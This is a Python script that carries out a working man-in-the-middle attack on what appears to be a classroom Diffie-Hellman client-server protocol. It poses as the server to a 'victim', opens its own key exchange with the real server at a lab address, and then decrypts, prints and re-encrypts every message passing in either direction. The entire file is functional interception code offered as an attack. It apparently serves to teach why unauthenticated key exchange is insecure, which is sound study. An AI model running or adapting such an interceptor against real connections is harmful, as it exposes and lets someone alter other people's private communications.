import socket
import threading
import base64

from dh import make_keypair, shared_secret
from keys import derive_key
from crypto_util import encrypt, decrypt


# --- framing (same as client.py and server.py) ---
def send_msg(sock, data):
    sock.sendall(base64.b64encode(data) + b"\n")


def recv_msg(reader):
    line = reader.readline()
    if not line:
        return None
    return base64.b64decode(line.strip())


LISTEN_PORT = 9000
REAL_SERVER = ("10.10.10.10", 8080)


def relay(src_reader, src_sock, K_in, dst_sock, K_out, label):
    try:
        while True:
            line = recv_msg(src_reader)
            if line is None:
                break
            plaintext = decrypt(K_in, line)
            print(label + plaintext.decode(errors="replace"), flush=True)
            send_msg(dst_sock, encrypt(K_out, plaintext))
    except (ConnectionError, OSError, ValueError) as e:
        print(label, "relay stopped:", e, flush=True)


def handle_victim(victim_sock):
    victim_reader = victim_sock.makefile('rb')

    # Side 1: talk to the victim as if we were the server
    try:
        raw_A = recv_msg(victim_reader)
        if raw_A is None:
            return
        A = int.from_bytes(raw_A, "big")

        a1, A1 = make_keypair()
        send_msg(victim_sock, A1.to_bytes(256, "big"))
        K1 = derive_key(shared_secret(a1, A))

        # Side 2: talk to the real server as if we were the client
        real_sock = socket.create_connection(REAL_SERVER)
        real_reader = real_sock.makefile('rb')

        a2, A2 = make_keypair()
        send_msg(real_sock, A2.to_bytes(256, "big"))

        raw_B = recv_msg(real_reader)
        if raw_B is None:
            return
        B = int.from_bytes(raw_B, "big")
        K2 = derive_key(shared_secret(a2, B))
    except (ConnectionError, OSError):
        return

    # Splice the two legs together, one thread per direction
    threading.Thread(
        target=relay,
        args=(victim_reader, victim_sock, K1, real_sock, K2, "[C->S] "),
        daemon=True,
    ).start()
    threading.Thread(
        target=relay,
        args=(real_reader, real_sock, K2, victim_sock, K1, "[S->C] "),
        daemon=True,
    ).start()


def main():
    listener = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    listener.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    listener.bind(('', LISTEN_PORT))
    listener.listen(5)
    print("MITM listening on port", LISTEN_PORT, flush=True)
    while True:
        conn, _ = listener.accept()
        threading.Thread(target=handle_victim, args=(conn,), daemon=True).start()


if __name__ == "__main__":
    main()
